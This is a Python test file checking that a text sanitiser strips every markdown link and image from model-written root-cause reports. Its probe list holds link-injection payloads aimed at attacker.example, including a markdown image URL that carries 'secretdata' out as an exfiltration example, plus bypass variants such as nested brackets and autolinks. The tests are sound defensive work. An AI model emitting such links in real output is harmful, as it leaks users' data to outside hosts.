"""`clean_model_text` removes every link from model-written text (security review M1), also with
nested brackets, over-long link text, autolinks, protocol-relative and bare-domain targets."""

import pytest

from roottrail_investigation.pipeline.rca_renderer import clean_model_text

PROBES = [
    "Restart pods ![x[1]](//attacker.example/p.png?d=secretdata)",
    "See [Fix[1]](attacker.example/login) now",
    "[" + "a" * 205 + "](attacker.example/x)",
    "img ![a](<//attacker.example/x.png>)",
    "auto <https://attacker.example> and attacker.example/x",
    "nested [a[b[c]]](https://attacker.example/x) deep",
    "[ref][1]\n[1]: https://attacker.example/x",
    "paren [x](https://attacker.example/a_(b)) end",
    "www.attacker.example and http://attacker.example/q",
]


@pytest.mark.parametrize("probe", PROBES)
def test_no_link_target_survives(probe: str) -> None:
    out = clean_model_text(probe, 1_000)
    assert "attacker.example/" not in out
    assert "//" not in out
    assert "](" not in out.replace(" ", "")
    assert "![" not in out
    assert "secretdata" not in out


def test_link_text_is_kept() -> None:
    assert clean_model_text("See [the runbook](https://x.example/r) now") == "See the runbook now"
    assert clean_model_text("See [Fix[1]](x.example/login) now") == "See Fix[1] now"


def test_ordinary_text_is_unchanged() -> None:
    text = "Deploy abc123 (10:02) raised p95 > 2 s in cart.go; roll back [E3]"
    assert clean_model_text(text) == text
